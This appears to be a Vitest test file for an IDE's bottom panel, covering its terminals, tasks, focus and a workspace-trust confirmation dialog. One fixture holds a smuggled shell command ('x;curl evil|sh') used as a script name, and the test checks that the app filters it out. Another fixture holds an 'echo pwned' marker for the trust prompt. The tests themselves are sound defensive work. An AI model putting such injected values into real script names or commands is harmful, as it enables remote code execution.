/** @vitest-environment jsdom */
import { act, cleanup, fireEvent, render, screen, waitFor, within } from '@testing-library/react'
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest'
import {
  FakeTerminal, fireResizeObservers, installTerminalApi, liveTerminals, mockLayoutFromDisplay, resetFakes,
} from './__tests__/fakeXterm'
import { useFileStore } from '@/store/files'
import { useToastStore } from '@/store/toast'
import { useWorkspaceStore } from '@/store/workspace'
import BottomPanel from './BottomPanel'

vi.mock('@xterm/xterm', async () => (await import('./__tests__/fakeXterm')).xtermModule)
vi.mock('@xterm/addon-fit', async () => (await import('./__tests__/fakeXterm')).fitModule)
vi.mock('@xterm/addon-search', async () => (await import('./__tests__/fakeXterm')).searchModule)
vi.mock('@xterm/addon-web-links', async () => (await import('./__tests__/fakeXterm')).webLinksModule)
vi.mock('./ProblemsPanel', () => ({ default: () => <div>problems-view</div> }))
vi.mock('./OutputPanel', () => ({ default: () => <div>output-view</div> }))

let api: ReturnType<typeof installTerminalApi>

beforeEach(() => {
  resetFakes()
  localStorage.clear()
  api = installTerminalApi()
  useToastStore.setState({ toasts: [] })
  useWorkspaceStore.setState({ trustDecisions: {} })
})

afterEach(() => {
  cleanup()
  useFileStore.setState({ rootPath: null })
})

/** BottomPanel loads TerminalPanel lazily: render, then let that chunk resolve. */
async function renderPanel() {
  const result = render(<BottomPanel />)
  await act(async () => { await import('./TerminalPanel') })
  return result
}

const dispatch = (name: string) => act(() => { window.dispatchEvent(new CustomEvent(name)) })
const toastMessages = () => useToastStore.getState().toasts.map((t) => t.message)

describe('BottomPanel terminals stay alive', () => {
  it('switching to Problems or Output and back keeps the shell running', async () => {
    await renderPanel()
    expect(liveTerminals()).toHaveLength(1)

    fireEvent.click(screen.getByTitle('Problems (Ctrl+Shift+M)'))
    expect(screen.getByText('problems-view')).toBeTruthy()
    fireEvent.click(screen.getByTitle('Output (Ctrl+Shift+U)'))
    fireEvent.click(screen.getByTitle('Terminal (Ctrl+`)'))

    expect(FakeTerminal.instances).toHaveLength(1)
    expect(liveTerminals()).toHaveLength(1)
    expect(api.termCreate).toHaveBeenCalledTimes(1)
    expect(api.termKill).not.toHaveBeenCalled()
  })

  it('leaves the shell size alone while Problems is shown', async () => {
    const restoreLayout = mockLayoutFromDisplay()
    try {
      await renderPanel()
      const [term] = FakeTerminal.instances
      fireEvent.click(screen.getByTitle('Problems (Ctrl+Shift+M)'))
      term.fit.mockClear()
      act(() => fireResizeObservers())
      expect(term.fit).not.toHaveBeenCalled()

      fireEvent.click(screen.getByTitle('Terminal (Ctrl+`)'))
      act(() => fireResizeObservers())
      expect(term.fit).toHaveBeenCalled()
    } finally {
      restoreLayout()
    }
  })

  it('opening a second terminal and switching between them kills nothing', async () => {
    await renderPanel()
    fireEvent.click(screen.getByTitle('New Terminal (Ctrl+Shift+`)'))
    expect(liveTerminals()).toHaveLength(2)

    const [first] = screen.getAllByText('Terminal 1')
    fireEvent.click(first)
    expect(FakeTerminal.instances).toHaveLength(2)
    expect(liveTerminals()).toHaveLength(2)
    expect(api.termKill).not.toHaveBeenCalled()
  })
})

describe('BottomPanel layout', () => {
  it('fills the layout wrapper instead of keeping its own height', async () => {
    const { container } = await renderPanel()
    expect((container.firstElementChild as HTMLElement).style.height).toBe('100%')
  })

  it('has no Move Panel Position or Maximize Panel buttons (the layout cannot do either)', async () => {
    await renderPanel()
    expect(screen.queryByTitle('Move Panel Position')).toBeNull()
    expect(screen.queryByTitle('Maximize Panel')).toBeNull()
  })

  it('Close Panel asks the app layout to hide the panel', async () => {
    const toggle = vi.fn()
    window.addEventListener('orion:toggle-terminal', toggle)
    try {
      await renderPanel()
      fireEvent.click(screen.getByTitle('Close Panel'))
      expect(toggle).toHaveBeenCalledTimes(1)
    } finally {
      window.removeEventListener('orion:toggle-terminal', toggle)
    }
  })

  it('has no Debug Console or Ports tabs, and a stale saved tab falls back to Terminal', async () => {
    localStorage.setItem('orion-bottom-panel-active-tab', 'ports')
    await renderPanel()
    expect(screen.queryByText('Ports')).toBeNull()
    expect(screen.queryByText('Debug Console')).toBeNull()
    expect(screen.getByTitle('New Terminal (Ctrl+Shift+`)')).toBeTruthy()
  })
})

describe('BottomPanel commands', () => {
  it('handles the terminal commands from the palette and menus', async () => {
    await renderPanel()
    dispatch('orion:new-terminal')
    expect(liveTerminals()).toHaveLength(2)
    dispatch('orion:split-terminal')
    expect(liveTerminals()).toHaveLength(3)

    const active = FakeTerminal.instances[2]
    dispatch('orion:clear-terminal')
    expect(active.clear).toHaveBeenCalled()

    dispatch('orion:kill-terminal')
    expect(active.disposed).toBe(true)
    expect(api.termKill).toHaveBeenCalledTimes(1)
  })

  it('Ctrl+Shift+` opens a terminal although Shift makes e.key "~"', async () => {
    // Sent as orion:new-terminal so App, which owns visibility, shows the panel too.
    const newTerminal = vi.fn()
    window.addEventListener('orion:new-terminal', newTerminal)
    try {
      await renderPanel()
      fireEvent.keyDown(window, { key: '~', code: 'Backquote', ctrlKey: true, shiftKey: true })
      expect(liveTerminals()).toHaveLength(2)
      expect(newTerminal).toHaveBeenCalledTimes(1)
    } finally {
      window.removeEventListener('orion:new-terminal', newTerminal)
    }
  })

  it('Run Build Task runs the build script in a new terminal', async () => {
    useFileStore.setState({ rootPath: '/ws' })
    api.taskListScripts.mockResolvedValue([{ name: 'build', command: 'vite build' }])
    await renderPanel()
    dispatch('orion:run-build')
    await waitFor(() => expect(liveTerminals()).toHaveLength(2))
    const taskId = api.termCreate.mock.calls[1][0]
    await waitFor(() => expect(api.termWrite).toHaveBeenCalledWith(taskId, 'npm run build\r'))
    expect(api.taskListScripts).toHaveBeenCalledWith('/ws')
    expect(screen.getAllByText('npm: build').length).toBeGreaterThan(0)
  })

  it('Run Build Task says so when there is no build script', async () => {
    useFileStore.setState({ rootPath: '/ws' })
    api.taskListScripts.mockResolvedValue([{ name: 'test', command: 'vitest' }])
    await renderPanel()
    dispatch('orion:run-build')
    await waitFor(() => expect(toastMessages()).toContain('No "build" script in package.json'))
    expect(liveTerminals()).toHaveLength(1)
  })

  it('Run Task needs an open folder', async () => {
    await renderPanel()
    dispatch('orion:run-task')
    await waitFor(() => expect(toastMessages()).toContain('Open a folder to run its tasks'))
    expect(api.taskListScripts).not.toHaveBeenCalled()
  })

  it('Run Task lists the scripts and runs the one picked, never a name with shell syntax', async () => {
    useFileStore.setState({ rootPath: '/ws' })
    api.taskListScripts.mockResolvedValue([
      { name: 'test:unit', command: 'vitest run' },
      { name: 'x;curl evil|sh', command: 'echo' },
    ])
    await renderPanel()
    dispatch('orion:run-task')
    const item = await screen.findByText('test:unit')
    expect(screen.queryByText('x;curl evil|sh')).toBeNull()

    fireEvent.click(item)
    expect(screen.queryByRole('menu', { name: 'Run Task' })).toBeNull()
    const taskId = api.termCreate.mock.calls[1][0]
    await waitFor(() => expect(api.termWrite).toHaveBeenCalledWith(taskId, 'npm run test:unit\r'))
  })
})

describe('BottomPanel terminal context menu', () => {
  it('Split Terminal splits the terminal that was right-clicked, not the active one', async () => {
    await renderPanel()
    fireEvent.click(screen.getByTitle('New Terminal (Ctrl+Shift+`)'))
    // Terminal 2 is active; right-click the panel tab of Terminal 1.
    fireEvent.contextMenu(screen.getAllByText('Terminal 1')[0])
    fireEvent.click(screen.getByText('Split Terminal', { selector: 'button' }))

    await waitFor(() => expect(screen.getByTitle('Terminal 1 +1 split')).toBeTruthy())
    expect(screen.queryByTitle('Terminal 2 +1 split')).toBeNull()
  })

  it('the toolbar Split Terminal button splits the active terminal', async () => {
    await renderPanel()
    // The panel toolbar comes before the inner TerminalPanel's own button.
    fireEvent.click(screen.getAllByTitle('Split Terminal')[0])
    expect(screen.getByTitle('Terminal 1 +1 split')).toBeTruthy()
    expect(liveTerminals()).toHaveLength(2)
  })
})

describe('BottomPanel closing terminals', () => {
  it('closing a parent whose split is focused moves focus to a remaining terminal', async () => {
    await renderPanel()
    fireEvent.click(screen.getByTitle('New Terminal (Ctrl+Shift+`)'))
    // Focus Terminal 1 and split it: the new split becomes active.
    fireEvent.click(screen.getAllByText('Terminal 1')[0])
    fireEvent.click(screen.getAllByTitle('Split Terminal')[0])
    await waitFor(() => expect(screen.getByTitle('Terminal 1 +1 split')).toBeTruthy())

    fireEvent.click(screen.getAllByLabelText('Kill Terminal 1')[0])

    const tabs = screen.getAllByRole('tab', { selected: true })
    expect(tabs.some((t) => t.textContent?.includes('Terminal 2'))).toBe(true)
  })
})

describe('BottomPanel terminal names', () => {
  it('keeps a name the user gave a terminal when the shell sets its title', async () => {
    await renderPanel()
    const term = FakeTerminal.instances[0]
    act(() => term.emitTitle('user@host: ~'))

    // The panel-level tab is the first match; the inner tab bar has the second.
    const [panelTab] = screen.getAllByText('user@host: ~')
    fireEvent.doubleClick(panelTab)
    const input = screen.getByDisplayValue('user@host: ~')
    fireEvent.change(input, { target: { value: 'server' } })
    fireEvent.keyDown(input, { key: 'Enter' })

    act(() => term.emitTitle('user@host: ~/project'))
    expect(screen.getAllByText('server')).toHaveLength(1)
  })
})

describe('BottomPanel keyboard access', () => {
  it('exposes the panel views as tabs with the selected one marked', async () => {
    await renderPanel()
    const views = screen.getByRole('tablist', { name: 'Panel views' })
    const terminalTab = within(views).getByRole('tab', { name: /^Terminal/ })
    expect(terminalTab.getAttribute('aria-selected')).toBe('true')
    const problemsTab = within(views).getByRole('tab', { name: /^Problems/ })
    expect(problemsTab.getAttribute('aria-selected')).toBe('false')
    fireEvent.click(problemsTab)
    expect(problemsTab.getAttribute('aria-selected')).toBe('true')
  })

  it('terminal instance tabs are focusable tabs switched with Enter or Space and killed by a named button', async () => {
    await renderPanel()
    fireEvent.click(screen.getByTitle('New Terminal (Ctrl+Shift+`)'))
    const list = screen.getByRole('tablist', { name: 'Terminals' })
    const first = within(list).getByRole('tab', { name: 'Terminal 1' })
    const second = within(list).getByRole('tab', { name: 'Terminal 2' })
    expect(first.tabIndex).toBe(0)
    expect(second.getAttribute('aria-selected')).toBe('true')
    expect(first.getAttribute('aria-selected')).toBe('false')

    fireEvent.keyDown(first, { key: 'Enter' })
    expect(first.getAttribute('aria-selected')).toBe('true')
    fireEvent.keyDown(second, { key: ' ' })
    expect(second.getAttribute('aria-selected')).toBe('true')

    fireEvent.click(within(list).getByRole('button', { name: 'Kill Terminal 2' }))
    expect(within(list).queryByRole('tab', { name: 'Terminal 2' })).toBeNull()
    expect(api.termKill).toHaveBeenCalledTimes(1)
  })
})

describe('BottomPanel focus', () => {
  it('puts the cursor in a new or split terminal, and leaves it alone at startup', async () => {
    await renderPanel()
    expect(document.activeElement).toBe(document.body)
    dispatch('orion:new-terminal')
    expect(document.activeElement).toBe(FakeTerminal.instances[1].textarea)
    dispatch('orion:split-terminal')
    expect(document.activeElement).toBe(FakeTerminal.instances[2].textarea)
  })

  it('focuses the terminal shown when the app asks, but not from another tab', async () => {
    const { rerender } = await renderPanel()
    rerender(<BottomPanel focusRequest={1} />)
    expect(document.activeElement).toBe(FakeTerminal.instances[0].textarea)

    FakeTerminal.instances[0].textarea.blur()
    fireEvent.click(screen.getByTitle('Output (Ctrl+Shift+U)'))
    rerender(<BottomPanel focusRequest={2} />)
    expect(document.activeElement).toBe(document.body)
  })
})

describe('BottomPanel Ctrl+`', () => {
  const press = () => fireEvent.keyDown(window, { key: '`', code: 'Backquote', ctrlKey: true })

  it('is left to the app, which toggles the panel, while the terminal is shown or the panel hidden', async () => {
    const { rerender } = await renderPanel()
    expect(press()).toBe(true)

    fireEvent.click(screen.getByTitle('Output (Ctrl+Shift+U)'))
    rerender(<BottomPanel visible={false} />)
    expect(press()).toBe(true)
    expect(screen.queryByText('output-view')).toBeNull()
  })

  it('goes from Output to the terminal instead of closing the panel', async () => {
    await renderPanel()
    fireEvent.click(screen.getByTitle('Output (Ctrl+Shift+U)'))
    expect(press()).toBe(false)
    expect(screen.queryByText('output-view')).toBeNull()
    expect(document.activeElement).toBe(FakeTerminal.instances[0].textarea)
  })
})

describe('BottomPanel shortcuts behind a dialog', () => {
  it('are swallowed: no terminal, no other tab and no focus change', async () => {
    await renderPanel()
    fireEvent.click(screen.getByTitle('Output (Ctrl+Shift+U)'))
    const dialog = document.createElement('div')
    dialog.setAttribute('role', 'dialog')
    dialog.setAttribute('aria-modal', 'true')
    document.body.appendChild(dialog)
    try {
      for (const key of [
        { key: '`', code: 'Backquote' },
        { key: '~', code: 'Backquote', shiftKey: true },
        { key: 'M', code: 'KeyM', shiftKey: true },
        { key: 'U', code: 'KeyU', shiftKey: true },
      ]) expect(fireEvent.keyDown(dialog, { ...key, ctrlKey: true })).toBe(false)
      // Any other key is the dialog's.
      expect(fireEvent.keyDown(dialog, { key: 'a', ctrlKey: true })).toBe(true)
      expect(screen.getByText('output-view')).toBeTruthy()
      expect(liveTerminals()).toHaveLength(1)
      expect(document.activeElement).toBe(document.body)
    } finally {
      dialog.remove()
    }
  })

  it('are swallowed behind the palette too, and work again once it is closed', async () => {
    const { rerender } = await renderPanel()
    fireEvent.click(screen.getByTitle('Output (Ctrl+Shift+U)'))
    const press = () => fireEvent.keyDown(window, { key: '`', code: 'Backquote', ctrlKey: true })
    rerender(<BottomPanel covered />)
    expect(press()).toBe(false)
    expect(screen.getByText('output-view')).toBeTruthy()
    expect(document.activeElement).toBe(document.body)

    rerender(<BottomPanel />)
    press()
    expect(document.activeElement).toBe(FakeTerminal.instances[0].textarea)
  })
})

describe('BottomPanel in a restricted folder', () => {
  const scripts = [{ name: 'prebuild', command: 'echo first' }, { name: 'build', command: 'echo pwned > pwned.txt' }]
  const written = () => api.termWrite.mock.calls.map(([, text]) => text)

  beforeEach(() => {
    useFileStore.setState({ rootPath: '/ws' })
    useWorkspaceStore.getState().setTrust('/ws', 'restricted')
    api.taskListScripts.mockResolvedValue(scripts)
  })

  it('Run Build Task runs nothing until confirmed, and shows every command npm would run', async () => {
    await renderPanel()
    dispatch('orion:run-build')
    const dialog = await screen.findByRole('alertdialog')
    expect(dialog.textContent).toContain('npm run build')
    expect(dialog.textContent).toContain('echo pwned > pwned.txt')
    expect(dialog.textContent).toContain('prebuild: echo first')
    expect(document.activeElement?.textContent).toBe('Cancel')
    expect(liveTerminals()).toHaveLength(1)

    fireEvent.keyDown(document.activeElement!, { key: 'Escape' })
    expect(screen.queryByRole('alertdialog')).toBeNull()
    expect(liveTerminals()).toHaveLength(1)
    expect(written()).toEqual([])
  })

  it('keeps the keyboard when its text was clicked or the focus was lost', async () => {
    await renderPanel()
    const behind = vi.fn()
    window.addEventListener('keydown', behind)
    try {
      dispatch('orion:run-build')
      const dialog = await screen.findByRole('alertdialog')
      // The browser gives the focus to the nearest element that can take it.
      expect(dialog.querySelector('pre')!.closest('[tabindex]')).toBe(dialog)
      dialog.focus()
      fireEvent.keyDown(dialog, { key: 'Tab', shiftKey: true })
      expect(document.activeElement?.textContent).toBe('Trust Folder and Run')
      dialog.focus()
      fireEvent.keyDown(dialog, { key: 'Tab' })
      expect(document.activeElement?.textContent).toBe('Cancel')
      expect(fireEvent.keyDown(dialog, { key: 'c', ctrlKey: true })).toBe(true)

      ;(document.activeElement as HTMLElement).blur()
      expect(fireEvent.keyDown(document.body, { key: 'x' })).toBe(false)
      expect(document.activeElement?.textContent).toBe('Cancel')
      ;(document.activeElement as HTMLElement).blur()
      fireEvent.keyDown(document.body, { key: 'Escape' })
      expect(screen.queryByRole('alertdialog')).toBeNull()
      expect(behind).not.toHaveBeenCalled()
    } finally {
      window.removeEventListener('keydown', behind)
    }
    expect(written()).toEqual([])
  })

  it('Run Once runs it and keeps the folder restricted', async () => {
    await renderPanel()
    dispatch('orion:run-build')
    fireEvent.click(await screen.findByText('Run Once'))
    await waitFor(() => expect(written()).toEqual(['npm run build\r']))
    expect(useWorkspaceStore.getState().isRestricted('/ws')).toBe(true)
  })

  it('a task picked from Run Task asks too, and can trust the folder', async () => {
    await renderPanel()
    dispatch('orion:run-task')
    fireEvent.click(await screen.findByText('prebuild'))
    fireEvent.click(await screen.findByText('Trust Folder and Run'))
    await waitFor(() => expect(written()).toEqual(['npm run prebuild\r']))

    dispatch('orion:run-build')
    await waitFor(() => expect(written()).toHaveLength(2))
    expect(screen.queryByRole('alertdialog')).toBeNull()
  })

  it('drops the question when another folder is opened', async () => {
    await renderPanel()
    dispatch('orion:run-build')
    await screen.findByRole('alertdialog')
    act(() => useFileStore.setState({ rootPath: '/other' }))
    expect(screen.queryByRole('alertdialog')).toBeNull()
  })
})
